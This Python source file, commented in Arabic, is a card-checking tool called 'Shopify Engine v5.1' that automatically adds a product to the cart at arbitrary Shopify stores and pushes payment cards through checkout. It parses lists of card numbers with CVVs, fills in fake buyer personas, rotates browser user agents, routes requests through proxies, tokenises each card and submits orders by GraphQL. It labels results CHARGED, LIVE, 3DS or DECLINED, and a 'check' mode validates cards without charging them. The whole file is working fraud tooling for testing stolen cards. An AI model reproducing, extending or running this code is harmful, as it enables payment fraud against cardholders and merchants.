"""
╔══════════════════════════════════════════════════════════════════════╗
║  SHOPIFY ENGINE v5.1 — محرك فحص Shopify Payments                     ║
║  • استخراج receipt_id من كل الأماكن                                   ║
║  • fallback — SubmitSuccess / SubmitAlreadyAccepted / Throttled      ║
║  • _find_receipt_id — بحث عميق                                        ║
║  • _check_order_status — فحص إضافي                                    ║
║  • كل إصلاحات v5                                                      ║
╚══════════════════════════════════════════════════════════════════════╝
"""

from __future__ import annotations

import asyncio
import json
import os
import random
import re
import time
from typing import Any, Dict, List, Optional, Tuple
from urllib.parse import urlparse

import httpx

# ═══════════════════════════════════════════════════════════════════════
#  الإعدادات
# ═══════════════════════════════════════════════════════════════════════
CREDIT = os.getenv("CREDIT_TEXT", "Shopify Engine v5.1")

TIMEOUT      = float(os.getenv("SHOPIFY_TIMEOUT", "90"))
POLLS        = int(os.getenv("SHOPIFY_POLLS", "15"))
POLL_DELAY   = float(os.getenv("SHOPIFY_POLL_DELAY", "3"))
VERIFY_SSL   = os.getenv("SHOPIFY_VERIFY_SSL", "false").lower() == "true"
HTTP2        = os.getenv("SHOPIFY_HTTP2", "false").lower() == "true"

SUCCESS = ("CHARGED", "APPROVED", "LIVE", "3DS")
ALL_STATUSES = ("CHARGED", "APPROVED", "LIVE", "3DS", "DECLINED", "ERROR", "SKIPPED")

UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
]

HTML_ACCEPT = (
    "text/html,application/xhtml+xml,application/xml;q=0.9,"
    "image/avif,image/webp,image/apng,*/*;q=0.8"
)

SESSION_ENDPOINTS = (
    "https://deposit.us.shopifycs.com/sessions",
    "https://checkout.pci.shopifyinc.com/sessions",
    "https://checkout.shopifycs.com/sessions",
)

SOFT_ERRORS = {
    "TAX_NEW_TAX_MUST_BE_ACCEPTED",
    "WAITING_PENDING_TERMS",
    "TAX_TERMS_NOT_ACCEPTED",
    "TERMS_NOT_ACCEPTED",
}

PERSONAS = (
    ("John",    "Smith",   "123 Main St",  "Portland", "ME", "04101", "2075550199"),
    ("Emily",   "Johnson", "456 Oak Ave",  "Portland", "ME", "04102", "2075550144"),
    ("Alex",    "Williams","789 Pine Rd",  "Portland", "ME", "04103", "2075550177"),
    ("Sarah",   "Brown",   "321 Elm St",   "Bangor",   "ME", "04401", "2075550123"),
    ("Michael", "Garcia",  "654 Maple Dr", "Lewiston", "ME", "04240", "2075550155"),
)

# ═══════════════════════════════════════════════════════════════════════
#  GraphQL
# ═══════════════════════════════════════════════════════════════════════
GRAPHQL_SUBMIT = (
    "mutation SubmitForCompletion($input:NegotiationInput!,$attemptToken:String!,"
    "$metafields:[MetafieldInput!],$postPurchaseInquiryResult:PostPurchaseInquiryResultCode,"
    "$analytics:AnalyticsInput){submitForCompletion(input:$input attemptToken:$attemptToken "
    "metafields:$metafields postPurchaseInquiryResult:$postPurchaseInquiryResult "
    "analytics:$analytics){...on SubmitSuccess{receipt{...ReceiptDetails __typename}__typename}"
    "...on SubmitAlreadyAccepted{receipt{...ReceiptDetails __typename}__typename}"
    "...on SubmitFailed{reason __typename}...on SubmitRejected{errors{...on NegotiationError"
    "{code localizedMessage __typename}__typename}__typename}...on Throttled{pollAfter pollUrl "
    "queueToken __typename}...on CheckpointDenied{redirectUrl __typename}"
    "...on SubmittedForCompletion{receipt{...ReceiptDetails __typename}__typename}__typename}}"
    "fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token __typename}"
    "...on ProcessingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id __typename}"
    "...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated "
    "__typename}__typename}__typename}__typename}"
)

GRAPHQL_POLL = (
    "query PollForReceipt($receiptId:ID!,$sessionToken:String!){receipt(receiptId:$receiptId,"
    "sessionInput:{sessionToken:$sessionToken}){...ReceiptDetails __typename}}"
    "fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token redirectUrl "
    "orderIdentity{buyerIdentifier id __typename}__typename}...on ProcessingReceipt{id pollDelay "
    "__typename}...on ActionRequiredReceipt{id action{...on CompletePaymentChallenge{offsiteRedirect "
    "url __typename}__typename}__typename}...on FailedReceipt{id processingError{...on PaymentFailed"
    "{code messageUntranslated hasOffsitePaymentMethod __typename}__typename}__typename}__typename}"
)


# ═══════════════════════════════════════════════════════════════════════
#  Helpers
# ═══════════════════════════════════════════════════════════════════════
def _ua() -> str:
    return random.choice(UAS)


def find_between(s: str, start: str, end: str) -> str:
    try:
        if start in s and end in s:
            return s.split(start, 1)[1].split(end, 1)[0]
    except Exception:
        pass
    return ""


def clean_site(site: str) -> str:
    s = str(site).strip().rstrip("/")
    if not s.startswith(("http://", "https://")):
        s = "https://" + s
    return s


def parse_card(raw: str) -> Optional[Tuple[str, str, str, str]]:
    if not raw:
        return None
    s = (str(raw).strip()
         .replace(" ", "").replace("/", "|").replace(":", "|")
         .replace(",", "|").replace(";", "|").replace("\t", "|"))
    parts = [p for p in s.split("|") if p]
    if len(parts) < 4:
        return None
    cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
    if not cc.isdigit() or not 12 <= len(cc) <= 19:
        return None
    if not mm.isdigit() or not 1 <= int(mm) <= 12:
        return None
    mm = mm.zfill(2)
    if not yy.isdigit():
        return None
    if len(yy) == 4:
        yy = yy[2:]
    elif len(yy) == 1:
        return None
    if not cvv.isdigit() or not 3 <= len(cvv) <= 4:
        return None
    return cc, mm, yy, cvv


def mask(card: str) -> str:
    """تشويش على البطاقة — 5108****2651"""
    s = str(card).replace(" ", "")
    num = re.split(r"[|/,;:]", s)[0]
    if len(num) < 10:
        return s
    return f"{num[:6]}{'x' * (len(num) - 10)}{num[-4:]}"


def persona() -> Dict[str, str]:
    f, l, a1, city, st, zp, ph = random.choice(PERSONAS)
    email = f"{f.lower()}.{l.lower()}{random.randint(1, 9999)}@gmail.com"
    return {
        "fname": f, "lname": l, "email": email, "phone": ph,
        "add1": a1, "city": city, "state_short": st, "zip": zp,
    }


def _json_or_text(resp: httpx.Response) -> Any:
    try:
        return resp.json()
    except Exception:
        return resp.text


def _decline_text(resp: httpx.Response) -> str:
    data = _json_or_text(resp)
    if isinstance(data, dict):
        errs = data.get("errors")
        if isinstance(errs, dict):
            out: List[str] = []
            for v in errs.values():
                out += [str(x) for x in v] if isinstance(v, list) else [str(v)]
            if out:
                return " | ".join(out)[:160]
        if isinstance(errs, list):
            return " | ".join(str(x) for x in errs)[:160]
        if data.get("message"):
            return str(data["message"])[:160]
    return f"HTTP {resp.status_code}"


def extract_direct_payment_gateway(html: str) -> Tuple[Optional[str], Optional[str]]:
    m = re.search(
        r'gid://shopify/DirectPaymentGateway/(\d+)[^}]{0,200}?name&quot;:&quot;([^&]+)&quot;',
        html,
    )
    if m:
        return f"gid://shopify/DirectPaymentGateway/{m.group(1)}", m.group(2)
    m = re.search(
        r'gid://shopify/DirectPaymentGateway/(\d+)[^}]{0,200}?"name"\s*:\s*"([^"]+)"',
        html,
    )
    if m:
        return f"gid://shopify/DirectPaymentGateway/{m.group(1)}", m.group(2)
    m = re.search(r'gid://shopify/DirectPaymentGateway/(\d+)', html)
    if m:
        return f"gid://shopify/DirectPaymentGateway/{m.group(1)}", "shopify_payments"
    return None, None


def _find_pmi_in_json(data: Any) -> Optional[str]:
    if isinstance(data, dict):
        for k, v in data.items():
            if k == "paymentMethodIdentifier" and isinstance(v, str) and v:
                return v
            result = _find_pmi_in_json(v)
            if result:
                return result
    elif isinstance(data, list):
        for item in data:
            result = _find_pmi_in_json(item)
            if result:
                return result
    return None


def _pick_variant(products: List[Dict]) -> Optional[Dict]:
    for p in products:
        for v in p.get("variants") or []:
            if v.get("available", True) and v.get("id"):
                return {"product": p, "variant": v}
    return None


def _find_receipt_id(obj: Any, depth: int = 0) -> Optional[str]:
    """بحث عميق عن receipt_id في أي مكان في الرد"""
    if depth > 10:
        return None
    if isinstance(obj, dict):
        # 1) receiptId / receipt_id
        for k in ("receiptId", "receipt_id", "receiptID"):
            v = obj.get(k)
            if isinstance(v, str) and v and "gid://" in v:
                return v
        # 2) receipt.id
        r = obj.get("receipt")
        if isinstance(r, dict):
            rid = r.get("id")
            if isinstance(rid, str) and rid:
                return rid
        # 3) id في ProcessedReceipt / ProcessingReceipt / ActionRequiredReceipt
        tn = obj.get("__typename")
        if tn in ("ProcessedReceipt", "ProcessingReceipt", "ActionRequiredReceipt"):
            rid = obj.get("id")
            if isinstance(rid, str) and rid:
                return rid
        # 4) استمر
        for v in obj.values():
            r = _find_receipt_id(v, depth + 1)
            if r:
                return r
    elif isinstance(obj, list):
        for item in obj:
            r = _find_receipt_id(item, depth + 1)
            if r:
                return r
    return None


def _find_order_identity(obj: Any, depth: int = 0) -> Optional[str]:
    """بحث عميق عن orderIdentity.id"""
    if depth > 10:
        return None
    if isinstance(obj, dict):
        oi = obj.get("orderIdentity")
        if isinstance(oi, dict):
            oid = oi.get("id")
            if isinstance(oid, str) and oid:
                return oid
        for v in obj.values():
            r = _find_order_identity(v, depth + 1)
            if r:
                return r
    elif isinstance(obj, list):
        for item in obj:
            r = _find_order_identity(item, depth + 1)
            if r:
                return r
    return None


def _find_token_receipt(obj: Any, depth: int = 0) -> Optional[str]:
    """بحث عميق عن token (لـ PollForReceipt)"""
    if depth > 10:
        return None
    if isinstance(obj, dict):
        # token في ProcessedReceipt
        tn = obj.get("__typename")
        if tn == "ProcessedReceipt":
            tok = obj.get("token")
            if isinstance(tok, str) and tok:
                return tok
        for v in obj.values():
            r = _find_token_receipt(v, depth + 1)
            if r:
                return r
    elif isinstance(obj, list):
        for item in obj:
            r = _find_token_receipt(item, depth + 1)
            if r:
                return r
    return None


# ═══════════════════════════════════════════════════════════════════════
#  ShopifyChecker
# ═══════════════════════════════════════════════════════════════════════
class ShopifyChecker:
    def __init__(self, timeout: Optional[float] = None):
        self.timeout = timeout or TIMEOUT

    @staticmethod
    def _res(status: str, message: str = "", **extra) -> Dict[str, Any]:
        d = {
            "status": status,
            "message": message or "-",
            "order": None,
            "price": None,
            "card": "",
            "site": "",
            "proxy": "direct",
            "elapsed": 0,
        }
        d.update(extra)
        return d

    @staticmethod
    def _log(log, msg: str) -> None:
        if callable(log):
            try:
                log(f"[shopify] {msg}")
            except Exception:
                pass

    def _client(self, proxy: Optional[str]) -> httpx.AsyncClient:
        kw = dict(
            follow_redirects=True,
            timeout=self.timeout,
            verify=VERIFY_SSL,
            http2=HTTP2,
        )
        hd = {"user-agent": _ua(), "accept-language": "en-US,en;q=0.9"}
        if proxy:
            try:
                return httpx.AsyncClient(proxy=proxy, headers=hd, **kw)
            except TypeError:
                return httpx.AsyncClient(proxies=proxy, headers=hd, **kw)
        return httpx.AsyncClient(headers=hd, **kw)

    async def check(
        self,
        site: str,
        cc: str,
        mm: str,
        yy: str,
        cvv: str,
        mode: str = "charge",
        proxy: Optional[str] = None,
        log=None,
    ) -> Dict[str, Any]:
        t0 = time.time()
        site = clean_site(site)
        card_str = f"{cc}|{mm}|{yy}|{cvv}"
        try:
            async with self._client(proxy) as s:
                res = await self._flow(s, site, cc, mm, yy, cvv, mode, log)
        except httpx.TimeoutException:
            res = self._res("ERROR", "Timeout")
        except httpx.RemoteProtocolError:
            res = self._res("ERROR", "GraphQL RemoteProtocolError")
        except httpx.HTTPError as e:
            res = self._res("ERROR", f"HTTP {type(e).__name__}")
        except Exception as e:
            res = self._res("ERROR", type(e).__name__)

        res.update(
            card=card_str,
            site=site,
            proxy=proxy or "direct",
            elapsed=round(time.time() - t0, 2),
        )
        return res

    @staticmethod
    def _extract_tokens(html_body: str) -> Dict[str, Optional[str]]:
        body = html_body

        session_token = None
        for pat in (
            r'name="serialized-sessionToken"\s+content="&quot;([^"]+)&quot;"',
            r'"serialized-sessionToken"\s*:\s*"([^"]+)"',
            r'name="serialized-sessionToken"\s+content="([^"]+)"',
            r'\\"serialized-sessionToken\\"\s*:\s*\\"([^\\"]+)\\"',
        ):
            m = re.search(pat, body)
            if m:
                session_token = m.group(1)
                break

        def pick(key: str) -> Optional[str]:
            for pat in (
                rf'{key}&quot;:&quot;([^&]+)&quot;',
                rf'"{key}"\s*:\s*"([^"]+)"',
                rf'{key}":\s*"([^"]+)"',
                rf'\\"{key}\\"\s*:\s*\\"([^\\"]+)\\"',
                rf'{key}["\']?\s*[:=]\s*["\']([^"\']+)["\']',
            ):
                mm = re.search(pat, body)
                if mm:
                    return mm.group(1)
            return None

        pmi = pick("paymentMethodIdentifier")
        stable_id = pick("stableId")
        queue_token = pick("queueToken")

        gateway_gid, gateway_name = extract_direct_payment_gateway(body)
        if not pmi and gateway_gid:
            pmi = gateway_gid

        return {
            "session_token": session_token,
            "stable_id": stable_id,
            "queue_token": queue_token,
            "pmi": pmi,
            "gateway_gid": gateway_gid,
            "gateway_name": gateway_name,
        }

    async def _flow(
        self,
        s: httpx.AsyncClient,
        site: str,
        cc: str,
        mm: str,
        yy: str,
        cvv: str,
        mode: str,
        log,
    ) -> Dict[str, Any]:
        L = lambda m: self._log(log, m)
        h = {"accept": HTML_ACCEPT, "user-agent": _ua()}
        host = urlparse(site).netloc

        # 1) products
        try:
            pr = await s.get(f"{site}/products.json?limit=50", headers=h)
            pdata = _json_or_text(pr)
            products = (pdata or {}).get("products") if isinstance(pdata, dict) else None
            if not products:
                return self._res("ERROR", "No products")
        except Exception as e:
            return self._res("ERROR", f"No products ({type(e).__name__})")

        picked = _pick_variant(products)
        if not picked:
            return self._res("SKIPPED", "No available variant")

        product = picked["product"]
        variant = picked["variant"]
        vid = variant["id"]
        handle = product["handle"]
        price = str(variant.get("price") or "")

        currency = ""
        try:
            cj0 = await s.get(f"{site}/cart.js", headers=h)
            c0 = _json_or_text(cj0)
            if isinstance(c0, dict):
                currency = c0.get("currency") or ""
        except Exception:
            pass
        price_txt = f"{price} {currency}".strip() if price else None
        L(f"product={handle} variant={vid} price={price_txt}")

        # 2) cart/add.js (5 attempts)
        added = False
        last_cart_err = ""
        tried = 0
        for p in products[:10]:
            if tried >= 5:
                break
            for v in p.get("variants") or []:
                if not v.get("available", True) or not v.get("id"):
                    continue
                tried += 1
                try:
                    ar = await s.post(
                        f"{site}/cart/add.js",
                        headers={
                            **h,
                            "content-type": "application/x-www-form-urlencoded",
                            "x-requested-with": "XMLHttpRequest",
                        },
                        data={"id": str(v["id"]), "quantity": "1", "form_type": "product"},
                    )
                except Exception as e:
                    last_cart_err = f"Cart {type(e).__name__}"
                    continue
                if ar.status_code == 200:
                    variant = v
                    product = p
                    vid = v["id"]
                    handle = p["handle"]
                    price = str(v.get("price") or "")
                    price_txt = f"{price} {currency}".strip() if price else None
                    added = True
                    break
                last_cart_err = f"Cart add {ar.status_code}"
            if added:
                break

        if not added:
            status = "SKIPPED" if "422" in last_cart_err else "ERROR"
            return self._res(status, last_cart_err or "Cart add failed", price=price_txt)

        # 3) cart.js
        try:
            cart = _json_or_text(await s.get(f"{site}/cart.js", headers=h))
        except Exception:
            return self._res("ERROR", "Cart read", price=price_txt)
        if not isinstance(cart, dict):
            return self._res("ERROR", "Cart JSON invalid", price=price_txt)

        token = cart.get("token")
        if not token:
            return self._res("ERROR", "No cart token", price=price_txt)

        # 4) checkout
        co_h = {
            **h,
            "content-type": "application/x-www-form-urlencoded",
            "origin": site,
            "referer": f"{site}/cart",
        }
        try:
            await s.get(f"{site}/checkout", headers=co_h)
            body_resp = await s.post(
                f"{site}/cart", headers=co_h,
                data={"checkout": "", "updates[]": "1"},
            )
        except Exception as e:
            return self._res("ERROR", f"Checkout {type(e).__name__}", price=price_txt)

        body = body_resp.text
        tokens = self._extract_tokens(body)

        # pmi fallback
        if not tokens["pmi"]:
            for extra_h in (
                {"accept": "application/json", "x-requested-with": "XMLHttpRequest"},
                {"accept": "text/html", "x-shopify-checkout": "1"},
                {"accept": "application/json", "x-shopify-checkout-one": "1"},
            ):
                try:
                    r2 = await s.get(f"{site}/checkout", headers={**co_h, **extra_h})
                    if r2.status_code == 200:
                        t2 = self._extract_tokens(r2.text)
                        for k in ("session_token", "queue_token", "stable_id", "pmi"):
                            if not tokens.get(k) and t2.get(k):
                                tokens[k] = t2[k]
                        if tokens["pmi"]:
                            break
                except Exception:
                    continue

            if not tokens["pmi"]:
                try:
                    jr_json = await s.get(f"{site}/checkouts/{token}.json",
                                          headers={**co_h, "accept": "application/json"})
                    if jr_json.status_code == 200:
                        pmi_found = _find_pmi_in_json(_json_or_text(jr_json))
                        if pmi_found:
                            tokens["pmi"] = pmi_found
                except Exception:
                    pass

        if not tokens["session_token"]:
            return self._res("ERROR", "No session token", price=price_txt)
        if not tokens["stable_id"]:
            return self._res("ERROR", "No stable id", price=price_txt)
        if not tokens["pmi"]:
            return self._res("SKIPPED", "No paymentMethodIdentifier & no DirectPaymentGateway",
                             price=price_txt)

        session_token = tokens["session_token"]
        queue_token = tokens["queue_token"] or ""
        stable_id = tokens["stable_id"]
        pmi = tokens["pmi"]

        p = persona()
        address = {
            "address1": p["add1"], "address2": "", "city": p["city"],
            "countryCode": "US", "postalCode": p["zip"], "company": "",
            "firstName": p["fname"], "lastName": p["lname"],
            "zoneCode": p["state_short"], "phone": p["phone"],
        }

        # 5) tokenize
        sessionid = None
        last_err = ""
        for ep in SESSION_ENDPOINTS:
            try:
                jr = await s.post(
                    ep,
                    headers={
                        "authority": urlparse(ep).netloc,
                        "accept": "application/json",
                        "content-type": "application/json",
                        "origin": "https://checkout.shopifycs.com",
                        "referer": "https://checkout.shopifycs.com/",
                        "user-agent": _ua(),
                    },
                    json={
                        "credit_card": {
                            "number": cc, "month": mm, "year": yy,
                            "verification_value": cvv,
                            "name": f"{p['fname']} {p['lname']}",
                        },
                        "payment_session_scope": host,
                    },
                )
                if jr.status_code == 200:
                    jdata = _json_or_text(jr)
                    if isinstance(jdata, dict) and jdata.get("id"):
                        sessionid = jdata["id"]
                        break
                else:
                    last_err = _decline_text(jr)
            except Exception as e:
                last_err = type(e).__name__

        if not sessionid:
            low = (last_err or "").lower()
            is_card = any(k in low for k in (
                "declin", "invalid", "expired", "insufficient",
                "cvv", "number", "card", "funds", "do not honor", "fraud"))
            status = "DECLINED" if is_card else "ERROR"
            return self._res(status, last_err or "Session failed", price=price_txt)

        if mode == "check":
            return self._res("LIVE", "Session created (not charged)", price=price_txt)

        await asyncio.sleep(1)

        # 6) GraphQL submit
        gql = f"{site}/checkouts/unstable/graphql"
        gh = {
            "authority": host, "accept": "application/json",
            "content-type": "application/json", "origin": site,
            "referer": f"{site}/", "user-agent": _ua(),
            "x-checkout-one-session-token": session_token,
            "x-checkout-web-deploy-stage": "production",
            "x-checkout-web-server-handling": "fast",
            "x-checkout-web-source-id": token,
            "connection": "close",
        }

        receipt_id: Optional[str] = None
        last_response: Optional[Dict] = None

        for attempt in range(3):
            payload = self._build_submit_payload(
                site=site, token=token, session_token=session_token,
                queue_token=queue_token, stable_id=stable_id,
                pmi=pmi, sessionid=sessionid, vid=vid,
                address=address, currency=currency or "USD", persona=p,
            )
            try:
                gr = await asyncio.wait_for(
                    s.post(gql, headers=gh, json=payload, timeout=90.0),
                    timeout=90.0,
                )
            except asyncio.TimeoutError:
                L(f"GraphQL timeout (attempt {attempt + 1})")
                if attempt < 2:
                    await asyncio.sleep(3)
                    continue
                return self._res("ERROR", "GraphQL timeout", price=price_txt)
            except httpx.RemoteProtocolError:
                L(f"GraphQL RemoteProtocolError (attempt {attempt + 1})")
                if attempt < 2:
                    await asyncio.sleep(3)
                    continue
                return self._res("ERROR", "GraphQL RemoteProtocolError", price=price_txt)
            except Exception as e:
                L(f"GraphQL {type(e).__name__} (attempt {attempt + 1})")
                if attempt < 2:
                    await asyncio.sleep(3)
                    continue
                return self._res("ERROR", f"GraphQL {type(e).__name__}", price=price_txt)

            if gr.status_code != 200:
                if attempt < 2:
                    await asyncio.sleep(2)
                    continue
                return self._res("ERROR", f"GraphQL {gr.status_code}", price=price_txt)

            gdata = _json_or_text(gr)
            if not isinstance(gdata, dict):
                return self._res("ERROR", "GraphQL parse", price=price_txt)

            last_response = gdata

            comp = (gdata.get("data") or {}).get("submitForCompletion") or {}
            tn = comp.get("__typename") or ""
            L(f"submit -> {tn} (attempt {attempt + 1})")

            # ⬅️ اطبع الرد الكامل إذا No receipt
            if not comp.get("receipt"):
                try:
                    L(f"FULL RESPONSE: {json.dumps(gdata, indent=2)[:1500]}")
                except Exception:
                    pass

            # ⬅️ استخراج receipt_id من كل الأماكن
            if not receipt_id:
                if isinstance(comp, dict) and comp.get("receipt"):
                    r = comp["receipt"]
                    if isinstance(r, dict):
                        receipt_id = r.get("id")
                        if receipt_id:
                            L(f"receipt_id from receipt.id: {receipt_id}")
                if not receipt_id:
                    receipt_id = _find_receipt_id(gdata)
                    if receipt_id:
                        L(f"receipt_id from _find_receipt_id: {receipt_id}")

            if tn == "SubmitFailed":
                reason = str(comp.get("reason") or "Failed")
                status = "ERROR" if reason == "GENERIC_ERROR" else "DECLINED"
                return self._res(status, reason, price=price_txt)

            if tn == "Throttled":
                wait = comp.get("pollAfter") or 2
                L(f"throttled, waiting {wait}s")
                try:
                    wait_f = min(float(wait), 10.0)
                except Exception:
                    wait_f = 2.0
                await asyncio.sleep(wait_f)
                if attempt < 2:
                    continue
                if receipt_id:
                    break
                # إذا Throttled بدون receipt_id — قد يكون الطلب قيد المعالجة
                return self._res("ERROR", "Throttled after retries (may still process)", price=price_txt)

            if tn == "CheckpointDenied":
                return self._res("ERROR", "Checkpoint denied", price=price_txt)

            if comp.get("errors"):
                codes = [e.get("code") for e in comp["errors"] if e.get("code")]
                msgs = [e.get("localizedMessage") for e in comp["errors"]
                        if e.get("localizedMessage")]
                hard = [c for c in codes if c not in SOFT_ERRORS]
                if hard:
                    if any(c == "GENERIC_ERROR" for c in hard):
                        if attempt < 2:
                            L("GENERIC_ERROR → retry")
                            await asyncio.sleep(2)
                            continue
                        return self._res("ERROR", "GENERIC_ERROR", price=price_txt)
                    return self._res("DECLINED", " | ".join(hard)[:160], price=price_txt)
                if msgs:
                    last_err = " | ".join(msgs)[:160]
                if attempt < 2:
                    await asyncio.sleep(2)
                    continue
                return self._res("DECLINED", last_err or "Soft errors", price=price_txt)

            if receipt_id:
                break

        # ⬅️ إذا ما في receipt_id — حاول استخراج order_id من الرد
        if not receipt_id:
            if last_response:
                order_id = _find_order_identity(last_response)
                if order_id:
                    L(f"order_id from _find_order_identity: {order_id}")
                    return self._res("CHARGED", f"Order {order_id}",
                                     order=order_id, price=price_txt)
                
                # ⬅️ حاول فحص order status من الـ checkout
                order_id = await self._check_order_status(s, site, token, log)
                if order_id:
                    return self._res("CHARGED", f"Order {order_id}",
                                     order=order_id, price=price_txt)
            
            return self._res("ERROR", "No receipt", price=price_txt)

        return await self._poll_receipt(
            s, gql, gh, receipt_id, session_token, price_txt, log,
        )

    async def _check_order_status(
        self,
        s: httpx.AsyncClient,
        site: str,
        token: str,
        log,
    ) -> Optional[str]:
        """فحص إضافي — قد يكون الطلب نجح لكن receipt_id مش مستخرج"""
        L = lambda m: self._log(log, m)
        try:
            r = await s.get(
                f"{site}/checkouts/{token}.json",
                headers={"accept": "application/json"},
            )
            if r.status_code == 200:
                data = _json_or_text(r)
                if isinstance(data, dict):
                    # ابحث عن order_id في الـ checkout
                    order_id = _find_order_identity(data)
                    if order_id:
                        L(f"order_id from checkout.json: {order_id}")
                        return order_id
                    # ابحث عن completed
                    if data.get("completed"):
                        L(f"checkout.json: completed=true")
                        return f"completed-{token[:12]}"
        except Exception as e:
            L(f"order status check error: {type(e).__name__}")
        return None

    async def _poll_receipt(
        self,
        s: httpx.AsyncClient,
        gql: str,
        gh: Dict[str, str],
        receipt_id: str,
        session_token: str,
        price_txt: Optional[str],
        log,
    ) -> Dict[str, Any]:
        L = lambda m: self._log(log, m)
        poll = {
            "query": GRAPHQL_POLL,
            "variables": {"receiptId": receipt_id, "sessionToken": session_token},
            "operationName": "PollForReceipt",
        }
        for i in range(POLLS):
            await asyncio.sleep(POLL_DELAY)
            try:
                prr = await s.post(gql, headers=gh, json=poll)
                if prr.status_code != 200:
                    continue
                pdata = _json_or_text(prr)
                if not isinstance(pdata, dict):
                    continue
                rec = (pdata.get("data") or {}).get("receipt") or {}
            except Exception as e:
                L(f"poll {i + 1} error: {type(e).__name__}")
                continue

            tn = rec.get("__typename") or ""
            L(f"poll {i + 1} -> {tn}")

            if tn == "ProcessedReceipt" or rec.get("orderIdentity"):
                oid = (rec.get("orderIdentity") or {}).get("id", "N/A")
                return self._res("CHARGED", f"Order {oid}",
                                 order=oid, price=price_txt)

            if tn == "ActionRequiredReceipt":
                return self._res("3DS", "3D Secure required", price=price_txt)

            if tn == "FailedReceipt":
                err = rec.get("processingError")
                if not isinstance(err, dict) or not err.get("code"):
                    return self._res("ERROR", "Unknown processing error",
                                     price=price_txt)
                code = str(err.get("code"))
                msg = str(err.get("messageUntranslated") or code)
                status = "ERROR" if code == "GENERIC_ERROR" else "DECLINED"
                return self._res(status, msg[:160], price=price_txt)

            if tn == "ProcessingReceipt":
                delay = rec.get("pollDelay")
                if isinstance(delay, (int, float)) and delay > 0:
                    await asyncio.sleep(min(delay, 5))

        return self._res("ERROR", "Poll timeout (may still process)", price=price_txt)

    @staticmethod
    def _build_submit_payload(
        *,
        site: str,
        token: str,
        session_token: str,
        queue_token: str,
        stable_id: str,
        pmi: str,
        sessionid: str,
        vid: Any,
        address: Dict[str, str],
        currency: str,
        persona: Dict[str, str],
    ) -> Dict[str, Any]:
        page_id = (
            f"{random.randint(0x10000000, 0xFFFFFFFF):08x}-"
            f"{random.randint(0x1000, 0xFFFF):04X}-"
            f"{random.randint(0x1000, 0xFFFF):04X}-"
            f"{random.randint(0x1000, 0x4FFF):04X}-"
            f"{random.randint(0x100000000000, 0xFFFFFFFFFFFF):012X}"
        )
        return {
            "query": GRAPHQL_SUBMIT,
            "variables": {
                "input": {
                    "checkpointData": None,
                    "sessionInput": {"sessionToken": session_token},
                    "queueToken": queue_token,
                    "discounts": {"lines": [], "acceptUnexpectedDiscounts": True},
                    "delivery": {
                        "deliveryLines": [{
                            "selectedDeliveryStrategy": {
                                "deliveryStrategyMatchingConditions": {
                                    "estimatedTimeInTransit": {"any": True},
                                    "shipments": {"any": True},
                                },
                                "options": {},
                            },
                            "targetMerchandiseLines": {
                                "lines": [{"stableId": stable_id}],
                            },
                            "destination": {"streetAddress": address},
                            "deliveryMethodTypes": ["SHIPPING"],
                            "expectedTotalPrice": {"any": True},
                            "destinationChanged": True,
                        }],
                        "noDeliveryRequired": [],
                        "useProgressiveRates": False,
                        "prefetchShippingRatesStrategy": None,
                    },
                    "merchandise": {
                        "merchandiseLines": [{
                            "stableId": stable_id,
                            "merchandise": {
                                "productVariantReference": {
                                    "id": f"gid://shopify/ProductVariantMerchandise/{vid}",
                                    "variantId": f"gid://shopify/ProductVariant/{vid}",
                                    "properties": [],
                                    "sellingPlanId": None,
                                    "sellingPlanDigest": None,
                                },
                            },
                            "quantity": {"items": {"value": 1}},
                            "expectedTotalPrice": {"any": True},
                            "lineComponentsSource": None,
                            "lineComponents": [],
                        }],
                    },
                    "payment": {
                        "totalAmount": {"any": True},
                        "paymentLines": [{
                            "paymentMethod": {
                                "directPaymentMethod": {
                                    "paymentMethodIdentifier": pmi,
                                    "sessionId": sessionid,
                                    "billingAddress": {"streetAddress": address},
                                    "cardSource": None,
                                },
                            },
                            "amount": {"any": True},
                            "dueAt": None,
                        }],
                        "billingAddress": {"streetAddress": address},
                    },
                    "buyerIdentity": {
                        "buyerIdentity": {
                            "presentmentCurrency": currency,
                            "countryCode": "US",
                        },
                        "contactInfoV2": {
                            "emailOrSms": {
                                "value": persona["email"],
                                "emailOrSmsChanged": False,
                            },
                        },
                        "marketingConsent": [
                            {"email": {"value": persona["email"]}}
                        ],
                        "shopPayOptInPhone": {"countryCode": "US"},
                    },
                    "tip": {"tipLines": []},
                    "taxes": {
                        "proposedAllocations": None,
                        "proposedTotalAmount": {
                            "value": {"amount": "0", "currencyCode": currency},
                        },
                        "proposedTotalIncludedAmount": None,
                        "proposedMixedStateTotalAmount": None,
                        "proposedExemptions": [],
                    },
                    "note": {"message": None, "customAttributes": []},
                    "localizationExtension": {"fields": []},
                    "nonNegotiableTerms": None,
                    "scriptFingerprint": {
                        "signature": None,
                        "signatureUuid": None,
                        "lineItemScriptChanges": [],
                        "paymentScriptChanges": [],
                        "shippingScriptChanges": [],
                    },
                    "optionalDuties": {"buyerRefusesDuties": False},
                },
                "attemptToken": f"{token}-{random.random()}",
                "metafields": [],
                "analytics": {
                    "requestUrl": f"{site}/checkouts/cn/{token}",
                    "pageId": page_id,
                },
            },
            "operationName": "SubmitForCompletion",
        }
